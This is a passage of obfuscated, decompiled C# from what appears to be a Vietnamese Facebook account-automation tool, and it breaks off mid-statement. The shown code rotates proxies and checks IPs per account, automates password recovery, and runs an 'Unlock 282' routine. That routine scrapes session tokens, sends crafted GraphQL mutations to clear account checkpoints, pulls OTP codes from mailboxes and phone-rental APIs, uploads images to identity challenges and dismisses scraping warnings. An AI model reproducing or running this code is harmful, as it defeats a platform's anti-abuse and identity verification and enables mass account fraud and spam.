						if (class10_0.int_1 > 0 || class10_0.C7003FA6())
						{
							string_2 = class10_0.A23F078B;
							if (string_2 == "")
							{
								string_2 = class10_0.method_1();
							}
							class10_0.int_0++;
							class10_0.int_1++;
							break;
						}
					}
					if (E638E032.smethod_3())
					{
						break;
					}
					if (GClass21.smethod_0("configGeneral").method_4("nudDelayCheckIP") > 0)
					{
						method_123(int_3, string_3 + "Delay after change ip {time}s...", GClass21.smethod_0("configGeneral").method_4("nudDelayCheckIP"));
					}
					bool flag5 = true;
					if (!GClass21.smethod_0("configGeneral").method_5("ckbKhongCheckIP"))
					{
						string_3 = "(IP: " + string_2.Split(':')[0] + ") ";
						method_123(int_3, string_3 + "Check IP...");
						text = GClass6.smethod_53(string_2);
						if (text == "")
						{
							flag5 = false;
						}
					}
					if (!flag5)
					{
						class10_0.int_0--;
						class10_0.int_1--;
						continue;
					}
					goto case 0;
				}
			case 13:
				method_123(int_3, GClass18.EB2AF72C("Đang lấy Api MinProxy..."));
				int_4 = ((GClass21.smethod_0("configGeneral").method_4("typeProxyMin") >= 2) ? 1 : 0);
				gclass4_0 = null;
				flag4 = false;
				num2 = 0;
				if (E638E032.smethod_3())
				{
					break;
				}
				lock (A4B41126)
				{
					while (!E638E032.smethod_3())
					{
						foreach (GClass4 item4 in B793048A)
						{
							if (item4.int_3 != 0)
							{
								if (gclass4_0 == null || item4.ACA6AB9C < gclass4_0.ACA6AB9C)
								{
									gclass4_0 = item4;
								}
								continue;
							}
							gclass4_0 = item4;
							break;
						}
						if (gclass4_0.ACA6AB9C < gclass4_0.int_4)
						{
							break;
						}
					}
					if (gclass4_0 != null)
					{
						gclass4_0.int_3++;
						gclass4_0.ACA6AB9C++;
						num2 = gclass4_0.ACA6AB9C;
						goto IL_06f2;
					}
				}
				goto IL_0953;
			case 14:
				method_123(int_3, "Get Proxy...");
				lock (A4B41126)
				{
					if (GClass21.smethod_0("configGeneral").method_4("typeRunObcProxy") == 0)
					{
						while (!E638E032.smethod_3())
						{
							AB38119B = null;
							List<A33C3A1C> list2 = new List<A33C3A1C>();
							foreach (A33C3A1C item5 in B793048A)
							{
								if (item5.CE1232BE)
								{
									if (item5.E4AD5C2B < item5.int_1)
									{
										list2.Add(item5);
									}
									else if (item5.int_0 == 0)
									{
										item5.method_0();
										item5.E4AD5C2B = 0;
									}
								}
							}
							for (int j = 0; j < list2.Count; j++)
							{
								if (list2[j].method_2(0))
								{
									AB38119B = list2[j];
									break;
								}
							}
							if (AB38119B != null)
							{
								string_2 = AB38119B.string_1;
								int_4 = AB38119B.B4325E8E;
								AB38119B.int_0++;
								AB38119B.E4AD5C2B++;
								break;
							}
						}
					}
					else
					{
						while (!E638E032.smethod_3())
						{
							AB38119B = null;
							List<A33C3A1C> list3 = new List<A33C3A1C>();
							foreach (GClass3 item6 in list_0)
							{
								if (item6.B5366AAB())
								{
									item6.method_2();
									list3.AddRange(item6.method_1());
								}
								else
								{
									list3.AddRange(item6.E895FE84());
								}
							}
							for (int k = 0; k < list3.Count; k++)
							{
								if (list3[k].method_2(0))
								{
									AB38119B = list3[k];
									break;
								}
							}
							if (AB38119B != null)
							{
								string_2 = AB38119B.string_1;
								int_4 = AB38119B.B4325E8E;
								AB38119B.int_0++;
								AB38119B.E4AD5C2B++;
								break;
							}
						}
					}
					if (E638E032.smethod_3())
					{
						method_123(int_3, string_3 + GClass18.EB2AF72C("Đã dừng!"));
						break;
					}
					if (GClass21.smethod_0("configGeneral").method_4("nudDelayCheckIP") > 0)
					{
						method_123(int_3, string_3 + "Delay after change ip {time}s...", GClass21.smethod_0("configGeneral").method_4("nudDelayCheckIP"));
					}
					bool flag3 = true;
					if (!GClass21.smethod_0("configGeneral").method_5("ckbKhongCheckIP"))
					{
						string_3 = "(IP: " + string_2 + ") ";
						method_123(int_3, string_3 + "Check IP...");
						text = GClass6.smethod_53(string_2, int_4);
						if (text == "")
						{
							AB38119B.CE1232BE = false;
							flag3 = false;
						}
					}
					if (!flag3)
					{
						AB38119B.int_0--;
						AB38119B.E4AD5C2B--;
						continue;
					}
					goto case 0;
				}
			case 9:
				if (GClass21.smethod_0("configGeneral").method_4("cbbProxy") == 0)
				{
					string_2 = method_132(int_3, "cProxy");
					int_4 = (string_2.EndsWith("*1") ? 1 : 0);
					if (string_2.EndsWith("*0") || string_2.EndsWith("*1"))
					{
						string_2 = string_2.Substring(0, string_2.Length - 2);
					}
				}
				else
				{
					string_2 = GClass21.smethod_0("configGeneral").method_3("txtProxy").smethod_7();
					if (string_2 == null)
					{
						string_2 = "";
					}
					int_4 = GClass21.smethod_0("configGeneral").method_4("cbbProxyType");
				}
				goto case 0;
			case 0:
			case 1:
			case 2:
				{
					if (GClass21.smethod_0("configGeneral").method_5("ckbKhongCheckIP"))
					{
						break;
					}
					if (num == 0 || num == 1 || num == 2 || num == 9)
					{
						if (string_2 != "")
						{
							string_3 = "(Proxy: " + string_2 + ") ";
						}
						method_123(int_3, string_3 + "Check IP...");
						text = GClass6.smethod_53(string_2, int_4);
						if (text == "")
						{
							if (string_2 != "")
							{
								method_123(int_3, string_3 + GClass18.EB2AF72C("Không thể kết nối proxy!"));
							}
							else
							{
								method_123(int_3, string_3 + GClass18.EB2AF72C("Không có kết nối Internet!"));
							}
							return false;
						}
					}
					string_3 = "(IP: " + ((string_2 == "") ? "" : (string_2 + "=>")) + text + ") ";
					break;
				}
				IL_06f2:
				method_123(int_3, GClass18.EB2AF72C("Đang lấy Proxy từ API..."));
				if (num2 > 1)
				{
					int num3 = 0;
					while (gclass4_0.C9303A2D)
					{
						GClass6.smethod_47(1.0);
						num3++;
						if (num3 > 60)
						{
							break;
						}
					}
					string_2 = gclass4_0.method_4();
				}
				else
				{
					while (!E638E032.smethod_3())
					{
						switch (gclass4_0.method_3())
						{
						case 0:
							method_123(int_3, GClass18.EB2AF72C("Đang lấy Proxy từ API: Chờ " + gclass4_0.Int32_3 + " s"));
							if (gclass4_0.Int32_3 > 10)
							{
								GClass6.smethod_47(10.0);
							}
							else if (gclass4_0.Int32_3 > 0)
							{
								GClass6.smethod_47(gclass4_0.Int32_3);
							}
							goto IL_07f0;
						case 1:
							string_2 = gclass4_0.String_0;
							gclass4_0.C9303A2D = false;
							goto IL_07f0;
						default:
							goto IL_07f0;
						case -2:
							method_123(int_3, GClass18.EB2AF72C("Api không đúng"));
							lock (A4B41126)
							{
								B793048A.Remove(gclass4_0);
							}
							break;
						case -1:
							method_123(int_3, GClass18.EB2AF72C("Api hết hạn"));
							lock (A4B41126)
							{
								B793048A.Remove(gclass4_0);
							}
							break;
						}
						goto IL_0ccf;
						IL_07f0:
						if (string_2 != "")
						{
							break;
						}
					}
				}
				if (!(string_2 == ""))
				{
					flag4 = true;
					if (GClass21.smethod_0("configGeneral").method_4("nudDelayCheckIP") > 0)
					{
						method_123(int_3, string_3 + "Delay check IP {time}s...", GClass21.smethod_0("configGeneral").method_4("nudDelayCheckIP"));
					}
					if (!GClass21.smethod_0("configGeneral").method_5("ckbKhongCheckIP"))
					{
						string_3 = "(IP: " + string_2 + ") ";
						method_123(int_3, string_3 + "Check IP...");
						text = GClass6.smethod_53(string_2, int_4);
						if (text == "")
						{
							flag4 = false;
						}
					}
				}
				goto IL_0953;
				IL_0953:
				if (!flag4)
				{
					gclass4_0.int_3--;
					gclass4_0.ACA6AB9C--;
					continue;
				}
				goto case 0;
			}
			break;
		}
		return true;
	}

	private void E1B4BF87(Class11 C3929D16, Class10 C584AF8B, GClass4 gclass4_0, A33C3A1C D083483A)
	{
		lock (DD17752E)
		{
			switch (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp"))
			{
			case 8:
				C3929D16?.method_3();
				break;
			default:
				C584AF8B?.method_0();
				break;
			case 13:
				gclass4_0?.method_2();
				break;
			case 14:
				D083483A?.method_1();
				break;
			case 0:
			case 1:
			case 2:
			case 9:
				break;
			}
		}
	}

	private string method_17(int FF9C1009, string string_2, int BC9E7EB1, GClass8 A32FD0AE, string B20596AA, string F230D803, int int_3)
	{
		if (GClass21.smethod_0("configGeneral").method_5("ckbQuenMatKhauByChrome"))
		{
			A00DA00E a00DA00E = E53C74AB(FF9C1009, string_2, A32FD0AE, BC9E7EB1, F230D803, int_3);
			if (a00DA00E == null || E638E032.smethod_3())
			{
				return "";
			}
			method_123(FF9C1009, string_2 + "Recover pass...");
			try
			{
				a00DA00E.method_14("https://www.facebook.com/?locale=en_US");
				a00DA00E.method_40(2.0);
				int tickCount = Environment.TickCount;
				for (int num = 300; !E638E032.smethod_3() && !a00DA00E.method_3() && Environment.TickCount - tickCount <= num * 1000; a00DA00E.method_40(2.0))
				{
					string text = a00DA00E.D817272A(0.0, new List<string> { "a[href*=\"facebook.com/recover/initiate/?privacy_mutation_token=\"]", "#identify_email", "[name=\"tryanotherway\"]", "button[name=\"reset_action\"]", "[href=\"/help/121104481304395\"]", "[href*=\"/help/contact/571927962827151\"]", "[href*=\"/help/177066345680802\"]" });
					string text2 = text;
					string text3 = text2;
					uint num2 = Class145.AE114F16(text3);
					if (num2 <= 2162358271u)
					{
						if (num2 == 726745865)
						{
							if (!(text3 == "#identify_email"))
							{
								continue;
							}
							if (a00DA00E.method_28("#identify_yourself_flow .uiBoxRed"))
							{
								string text4 = a00DA00E.B2906888("#identify_yourself_flow .uiBoxRed>div");
								if (text4 != "")
								{
									return text4;
								}
							}
							a00DA00E.D4AB1315("#identify_email", B20596AA);
							a00DA00E.method_40(1.0);
							a00DA00E.F51C9FAA("[name=\"did_submit\"]");
							continue;
						}
						if (num2 == 1115417188)
						{
							if (!(text3 == "[href=\"/help/121104481304395\"]"))
							{
								continue;
							}
							return GClass18.EB2AF72C("Ta\u0300i khoa\u0309n đa\u0303 bi\u0323 kho\u0301a!");
						}
						if (num2 != 2162358271u || !(text3 == "a[href*=\"facebook.com/recover/initiate/?privacy_mutation_token=\"]"))
						{
							continue;
						}
					}
					else
					{
						if (num2 <= 3455351771u)
						{
							switch (num2)
							{
							case 3455351771u:
								if (!(text3 == "[href*=\"/help/177066345680802\"]"))
								{
									continue;
								}
								break;
							case 2798629971u:
								if (!(text3 == "[href*=\"/help/contact/571927962827151\"]"))
								{
									continue;
								}
								break;
							default:
								continue;
							}
							return GClass18.EB2AF72C("Chặn tính năng!");
						}
						if (num2 != 3861603172u)
						{
							if (num2 == 4160056369u && text3 == "button[name=\"reset_action\"]")
							{
								if (a00DA00E.method_28("[name=\"n\"]"))
								{
									return "true";
								}
								a00DA00E.F51C9FAA(text);
							}
							continue;
						}
						if (!(text3 == "[name=\"tryanotherway\"]"))
						{
							continue;
						}
					}
					a00DA00E.F51C9FAA(text);
				}
			}
			catch
			{
			}
			finally
			{
				a00DA00E.method_31();
			}
			return GClass18.EB2AF72C("Gư\u0309i yêu câ\u0300u thâ\u0301t ba\u0323i!");
		}
		string text5 = "";
		int num3 = 0;
		while (true)
		{
			if (num3 < 3)
			{
				text5 = ADBF772A.smethod_17(B20596AA, F230D803, int_3);
				if (text5 == "true")
				{
					break;
				}
				num3++;
				continue;
			}
			return text5;
		}
		return text5;
	}

	private void method_18(int C42CDF20, string string_2, string AF296B04, string C383BC14, int DE94FB80)
	{
		var (text, text2) = ADBF772A.ABAD43A1(AF296B04, C383BC14, DE94FB80);
		if (text2 != "")
		{
			method_124(C42CDF20, text2);
		}
		if (text2.Contains("282") && text != "")
		{
			A5325FBA(C42CDF20, "cStatus282", text, "status282");
			text = text2;
		}
		if (text == "")
		{
			text = text2;
		}
		method_123(C42CDF20, string_2 + text + "!");
		string text3 = (text2 + text).ToLower();
		if (text3.Contains("live"))
		{
			method_134(C42CDF20, 2);
		}
		else if (text3.Contains("checkpoint"))
		{
			method_134(C42CDF20, 1);
		}
	}

	private int A23C37B9(D182BC38 d182BC38_0, string string_2 = "")
	{
		if (string_2 == "")
		{
			string_2 = method_21(d182BC38_0, "https://mobile.facebook.com");
		}
		string string_3 = "https://mobile.facebook.com" + Regex.Match(string_2, "(/checkpoint/1501092823525282/logout/.*?)\"").Groups[1].Value.Replace("&amp;", "&");
		string_2 = method_21(d182BC38_0, string_3);
		string value = Regex.Match(string_2, "sau (\\d+) ngày").Groups[1].Value;
		if (value == "")
		{
			value = Regex.Match(string_2, "are (\\d+) days").Groups[1].Value;
		}
		if (value == "")
		{
			value = Regex.Match(string_2, "in (\\d+) days").Groups[1].Value;
		}
		if (value == "")
		{
			value = Regex.Match(string_2, "have (\\d+) days").Groups[1].Value;
		}
		if (GClass6.A634CC94(value))
		{
			return Convert.ToInt32(value);
		}
		return -1;
	}

	private int method_19(A00DA00E F280D513, string E9033D84 = "")
	{
		F280D513.B33FF529();
		string text = F280D513.method_24(F280D513.method_13());
		if (E9033D84 == "")
		{
			E9033D84 = F280D513.method_46(text);
		}
		string string_ = text + Regex.Match(E9033D84, "(/checkpoint/1501092823525282/logout/.*?)\"").Groups[1].Value.Replace("&amp;", "&");
		E9033D84 = F280D513.method_46(string_);
		string value = Regex.Match(E9033D84, "sau (\\d+) ngày").Groups[1].Value;
		if (value == "")
		{
			value = Regex.Match(E9033D84, "are (\\d+) days").Groups[1].Value;
		}
		if (value == "")
		{
			value = Regex.Match(E9033D84, "in (\\d+) days").Groups[1].Value;
		}
		if (value == "")
		{
			value = Regex.Match(E9033D84, "have (\\d+) days").Groups[1].Value;
		}
		if (GClass6.A634CC94(value))
		{
			return Convert.ToInt32(value);
		}
		return -1;
	}

	private string method_20(D182BC38 d182BC38_0, string string_2)
	{
		string text = "";
		for (int i = 0; i < 5; i++)
		{
			try
			{
				byte[] inArray = d182BC38_0.A63FB236(string_2);
				text = Convert.ToBase64String(inArray);
				if (text != "")
				{
					return text;
				}
			}
			catch (Exception)
			{
				text = "";
			}
			GClass6.smethod_47(1.0);
		}
		return text;
	}

	private string method_21(D182BC38 d182BC38_0, string string_2)
	{
		string result = "";
		for (int i = 0; i < 5; GClass6.smethod_47(1.0), i++)
		{
			try
			{
				result = d182BC38_0.DEA5CE91(string_2);
			}
			catch (Exception)
			{
				result = "";
				continue;
			}
			break;
		}
		return result;
	}

	private string method_22(D182BC38 d182BC38_0, string E7BF52B1, string CB370632)
	{
		string result = "";
		for (int i = 0; i < 5; GClass6.smethod_47(1.0), i++)
		{
			try
			{
				result = d182BC38_0.method_0(E7BF52B1, CB370632);
			}
			catch (Exception)
			{
				result = "";
				continue;
			}
			break;
		}
		return result;
	}

	private void method_23(int int_3, string FCA0010E, D182BC38 d182BC38_0, string string_2 = "", A00DA00E D1A8B007 = null)
	{
		string text = "";
		int num = 3;
		while (true)
		{
			num--;
			if (num >= 0)
			{
				try
				{
					method_123(int_3, FCA0010E + "Unlock 282...");
					string text2 = GClass6.A180121F(d182BC38_0.D2B76BA5(), "c_user=(\\d+)");
					int num2 = GClass21.smethod_0("configCheckpoint").method_4("typeSim");
					int num3 = 0;
					int num4 = 3;
					int num5 = 0;
					int num6 = 1;
					int num7 = 0;
					int num8 = GClass21.smethod_0("configCheckpoint").method_4("nudLimitCountGetPhone", 3);
					string text3 = "";
					if (GClass21.smethod_0("configCheckpoint").method_5("ckbLanguage"))
					{
						lock (list_4)
						{
							if (list_4.Count == 0)
							{
								list_4 = GClass21.smethod_0("configCheckpoint").method_1("txtLanguage").Split(new char[1] { ',' }, StringSplitOptions.RemoveEmptyEntries)
									.ToList();
							}
							if (list_4.Count > 0)
							{
								text3 = list_4.First();
								list_4.Remove(text3);
								text3 = text3.Trim();
							}
						}
					}
					string text4 = "";
					string text5 = "";
					string text6 = "";
					string text7 = "";
					int num9 = GClass21.smethod_0("configCheckpoint").method_4("cbbTypeMail");
					List<string> list = GClass21.smethod_0("configCheckpoint").method_3("lstMailDomain");
					if (GClass21.smethod_0("configCheckpoint").method_5("ckbAddMail") && num9 == 1 && list.Count == 0)
					{
						break;
					}
					string text8 = "";
					if (list.Count > 0)
					{
						text8 = list.OrderBy((string string_0) => Guid.NewGuid()).First();
					}
					List<string> list2 = GClass21.smethod_0("configCheckpoint").method_3("lstDomain");
					if (GClass21.smethod_0("configCheckpoint").method_5("ckbAddMail") && num9 == 2 && list2.Count == 0)
					{
						break;
					}
					if (list2.Count > 0)
					{
						list2.OrderBy((string E1A74291) => Guid.NewGuid()).First();
					}
					string text9 = "";
					string text10 = "";
					string text11 = "";
					List<string> list3 = new List<string>();
					string dEA907A = d182BC38_0.DEA5CE91("https://www.facebook.com/checkpoint/1501092823525282/?next=https%3A%2F%2Fwww.facebook.com%2F");
					string text12 = GClass6.A180121F(dEA907A, "\"LSD\",\\[\\],{\"token\":\"(.*?)\"");
					text = GClass6.A180121F(dEA907A, "\"DTSGInitialData\",\\[\\],{\"token\":\"(.*?)\"");
					if (text == "")
					{
						method_123(int_3, FCA0010E + "Unlock 282 Fail (Please try again 1)");
						break;
					}
					int num10 = -1;
					try
					{
						num10 = Convert.ToInt32(GClass6.A180121F(dEA907A, "\"log_out_uri\":\".*?\",\"title\":\".*? (\\d+) .*?\"}}}}"));
					}
					catch (Exception)
					{
					}
					JObject jObject = null;
					string text13 = "av=" + text2 + "&__user=" + text2 + "&__a=1&__req=7&__hs=20015.HYP%3Acomet_pkg.2.1..2.1&dpr=3&__ccg=EXCELLENT&__rev=1017496172&__s=pljtfv%3Aznp1jt%3Apkw3sx&__hsi=7427386731673553225&__dyn=7xeXxa1mxu1syaxG4Vp41twWwIxu13w8CewSwAyUco2qwJyE2OwpUe8hwaG0Z82_CwjE1xoswMwto2awgo9oO0n24oaEd82lwv89k2C1Fwc60D8vwRwlE-U2exi4UaEW0Loco4i5o2eUlwhE2Lx-0luVEbUGdG1Jw9h08O321Lwqo5B0bK1Iwqo2swEwkFU-4EdrwsUbUaU3yw&__csr=hJEJaIggyTtZ5RZlhdL8J9bviP5h6nkNpkhp2tltppFl-AaBykJprVbCghKjAgS8KcppWyECqq5pqDKQWVomwVxG3K4E5S0LUdpodEaHwpo5u0h-0A9U-09swqo4-m0PE1do0Rh1q3F0UUhw9m0d6w14K0tu03bC06q-00hl208Nw0Nzw4ZwwwjU0Ci1exe5WoK06So0De0709orx2ECp2otCga805vSew38o08NGa3e2Je9m&__comet_req=15&fb_dtsg=" + text + "&jazoest=25772&lsd=" + text12 + "&__spin_r=1017496172&__spin_b=trunk&__spin_t=1729323233&fb_api_caller_class=RelayModern&";
					string text14 = "useUFACSubmitActionMutation";
					string cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%221%22%2C%22actor_id%22%3A%22" + text2 + "%22%2C%22action%22%3A%22PROCEED%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A3%7D&server_timestamps=true&doc_id=27138611312450305";
					dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
					{
						"x-fb-friendly-name: " + text14,
						"x-fb-lsd: " + text12
					});
					if (dEA907A.Contains("errorSummary"))
					{
						method_123(int_3, FCA0010E + "Unlock 282 Fail (Please try again 2)");
						break;
					}
					int tickCount = Environment.TickCount;
					for (; !E638E032.smethod_3(); GClass6.smethod_47(1.0))
					{
						try
						{
							jObject = JObject.Parse(dEA907A);
						}
						catch (Exception)
						{
						}
						switch (GClass6.smethod_72(dEA907A, new List<string> { "UFACBotCaptchaState", "UFACContactPointChallengeSetContactPointState", "UFACContactPointChallengeSubmitCodeState", "email", "UFACImageUploadChallengeState", "UFACAwaitingReviewState" }))
						{
						default:
							if (!dEA907A.Contains("571927962827151"))
							{
								if (!dEA907A.Contains("828281030927956"))
								{
									if (!dEA907A.Contains("m_login_email"))
									{
										if (dEA907A.Contains("601051028565049"))
										{
											method_123(int_3, FCA0010E + "Click dismiss...");
											text14 = "FBScrapingWarningMutation";
											cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%7D&server_timestamps=true&doc_id=6339492849481770";
											dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
											{
												"x-fb-friendly-name: " + text14,
												"x-fb-lsd: " + text12
											});
											goto case "email";
										}
										dEA907A = d182BC38_0.DEA5CE91("https://www.facebook.com/");
										string text27 = d182BC38_0.method_4();
										if (text27.Contains("828281030927956"))
										{
											method_124(int_3, "Checkpoint: 956");
											method_123(int_3, FCA0010E + "Checkpoint 956!");
											method_134(int_3, 1);
										}
										else if (text27.Contains("facebook.com/gettingstarted") || (dEA907A.Contains("href=\"/menu/bookmarks/") && dEA907A.Contains("id=\"mbasic_logout_button\"")) || (dEA907A.Contains("id=\"MComposer\"") && dEA907A.Contains("id=\"MBackNavBar\"")) || dEA907A.Contains("\"is_checkpointed\":false"))
										{
											method_124(int_3, "Live");
											method_123(int_3, FCA0010E + "Unlock checkpoint success");
											method_134(int_3, 2);
										}
										else
										{
											method_123(int_3, FCA0010E + "Unlock 282 Fail (Please try again 3)");
										}
										break;
									}
									method_123(int_3, FCA0010E + "Unlock 282 Fail (1)");
									break;
								}
								method_124(int_3, "Checkpoint: 956");
								method_123(int_3, FCA0010E + "Checkpoint 956!");
								method_134(int_3, 1);
								break;
							}
							method_123(int_3, FCA0010E + "Unlock 282 Fail (Spam)");
							break;
						case "UFACImageUploadChallengeState":
						{
							if (text9 != "")
							{
								A5325FBA(int_3, "cEmail", text9, "email");
								A5325FBA(int_3, "cPassMail", text10, "passmail");
								method_127(int_3, "cMailRecovery", "");
								text9 = "";
							}
							bool flag = dEA907A.Contains("ACTOR_ACCOUNTABILITY") || dEA907A.Contains("UFACIVSImageUploadScreenState") || dEA907A.Contains("DECEPTIVE_PERSONA");
							bool flag2 = dEA907A.Contains("UFACIVSSelfieVideoUploadScreenState");
							if (!(!GClass21.smethod_0("configCheckpoint").method_5("ckbImage") || flag2))
							{
								if (!flag || D1A8B007 == null)
								{
									method_123(int_3, FCA0010E + "Up image...");
									string text28 = method_144(text2);
									if (!(text28 == ""))
									{
										if (D1A8B007 != null)
										{
											D1A8B007.F49F5326();
											D1A8B007.method_40(2.0);
											if (D1A8B007.method_13().Contains("828281030927956"))
											{
												method_124(int_3, "Checkpoint: 956");
												method_123(int_3, FCA0010E + "Checkpoint 956!");
												method_134(int_3, 1);
												break;
											}
											D1A8B007.method_48();
											if (D1A8B007.A0A8C185(text28))
											{
												cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%221%22%2C%22actor_id%22%3A%22" + text2 + "%22%2C%22action%22%3A%22PROCEED%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A3%7D&server_timestamps=true&doc_id=27138611312450305";
												dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
												{
													"x-fb-friendly-name: " + text14,
													"x-fb-lsd: " + text12
												});
												if (dEA907A.Contains("errorSummary"))
												{
													method_123(int_3, FCA0010E + "Unlock 282 Fail (Please try again 2)");
													break;
												}
											}
										}
										else
										{
											dEA907A = d182BC38_0.method_2($"https://rupload.facebook.com/checkpoint_1501092823525282_media_upload/{Guid.NewGuid()}?__user={text2}&__a=1&fb_dtsg={text}", text28);
											string text29 = GClass6.A180121F(dEA907A, "\"h\":\"(.*?)\"");
											if (text29 == "")
											{
												method_123(int_3, FCA0010E + "Up image fail!");
												A5325FBA(int_3, "cStatus282", "Image-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
												break;
											}
											cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%221%22%2C%22actor_id%22%3A%22100079885670289%22%2C%22action%22%3A%22UPLOAD_IMAGE%22%2C%22image_upload_handle%22%3A%22" + text29 + "%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A1%7D&server_timestamps=true&doc_id=27138611312450305";
											dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
											{
												"x-fb-friendly-name: " + text14,
												"x-fb-lsd: " + text12
											});
										}
										if (!text28.Contains("Image282\\" + text2 + ".png"))
										{
											GClass6.smethod_66(text28);
										}
										goto case "email";
									}
									method_123(int_3, FCA0010E + GClass18.EB2AF72C("Không tìm thấy ảnh!"));
									A5325FBA(int_3, "cStatus282", "Image-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
									break;
								}
								method_123(int_3, FCA0010E + GClass18.EB2AF72C("Fb yêu cầu giấy tờ tùy thân!"));
								A5325FBA(int_3, "cStatus282", "Image (CMT)-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
								break;
							}
							if (flag)
							{
								method_123(int_3, FCA0010E + GClass18.EB2AF72C("Fb yêu cầu giấy tờ tùy thân!"));
								A5325FBA(int_3, "cStatus282", "Image (CMT)-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
							}
							else if (flag2)
							{
								method_123(int_3, FCA0010E + GClass18.EB2AF72C("Fb yêu cầu gư\u0309i video!"));
								A5325FBA(int_3, "cStatus282", "Image (Video)-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
							}
							else
							{
								method_123(int_3, FCA0010E + GClass18.EB2AF72C("Fb yêu cầu gửi ảnh!"));
								A5325FBA(int_3, "cStatus282", "Image-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num10 == -1) ? "" : $"-{num10} ngày"), "status282");
							}
							break;
						}
						case "UFACContactPointChallengeSubmitCodeState":
							if (text7 == "" && text9 == "")
							{
								cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%222%22%2C%22actor_id%22%3A%22" + text2 + "%22%2C%22action%22%3A%22UNSET_CONTACT_POINT%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A1%7D&server_timestamps=true&doc_id=27138611312450305";
								dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
								{
									"x-fb-friendly-name: " + text14,
									"x-fb-lsd: " + text12
								});
							}
							else
							{
								num5++;
								if (num2 == 37 && num5 > 1)
								{
									num5 = 0;
									cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%222%22%2C%22actor_id%22%3A%22" + text2 + "%22%2C%22action%22%3A%22UNSET_CONTACT_POINT%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A1%7D&server_timestamps=true&doc_id=27138611312450305";
									dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
									{
										"x-fb-friendly-name: " + text14,
										"x-fb-lsd: " + text12
									});
								}
								else
								{
									method_123(int_3, FCA0010E + GClass18.EB2AF72C("Get otp " + text7 + "..."));
									string text26 = "";
									if (text7 == "" && text9 != "")
									{
										switch (num9)
										{
										case 0:
											text26 = F2AFC01F.GetOtpFromEmail(5, text9, text10, text11, 90, "", "");
											if (text26 == "fail")
											{
												num5 = num6;
												text26 = "";
											}
											break;
										case 1:
											text26 = F2AFC01F.smethod_0(5, text8, text9);
											break;
										case 2:
											text26 = F2AFC01F.E0853D99(5, text9, 120, "", "");
											break;
										}
									}
									else if (num2 == 37)
									{
										text7 = text7.Replace("+1", "").Replace("+84", "");
										text26 = D61FBF2D(null, text3, text7, GClass21.smethod_0("configCheckpoint").method_4("nudTime") / num6);
									}
									else
									{
										text7 = text7.Replace("+1", "").Replace("+84", "");
										text26 = GClass2.smethod_56(num2, GClass21.smethod_0("configCheckpoint").method_1("txtApiPhone_" + num2), text5, text7, GClass21.smethod_0("configCheckpoint").method_4("nudTime") / num6);
									}
									if (text26.Trim() != "" && !list3.Contains(text26))
									{
										list3.Add(text26);
										cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%225%22%2C%22actor_id%22%3A%22" + text2 + "%22%2C%22action%22%3A%22SUBMIT_CODE%22%2C%22code%22%3A%22" + text26 + "%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A1%7D&server_timestamps=true&doc_id=27138611312450305";
										dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
										{
											"x-fb-friendly-name: " + text14,
											"x-fb-lsd: " + text12
										});
										if (dEA907A.Contains("\"errors\""))
										{
											cA = text13 + "fb_api_req_friendly_name=" + text14 + "&variables=%7B%22designSystem%22%3A%22FDS%22%2C%22input%22%3A%7B%22client_mutation_id%22%3A%224%22%2C%22actor_id%22%3A%22" + text2 + "%22%2C%22action%22%3A%22RESEND_CODE%22%2C%22caller%22%3Anull%2C%22enrollment_id%22%3Anull%7D%2C%22scale%22%3A1%7D&server_timestamps=true&doc_id=27138611312450305";
											dEA907A = d182BC38_0.method_1("https://www.facebook.com/api/graphql/", cA, "application/x-www-form-urlencoded", new string[2]
											{
												"x-fb-friendly-name: " + text14,
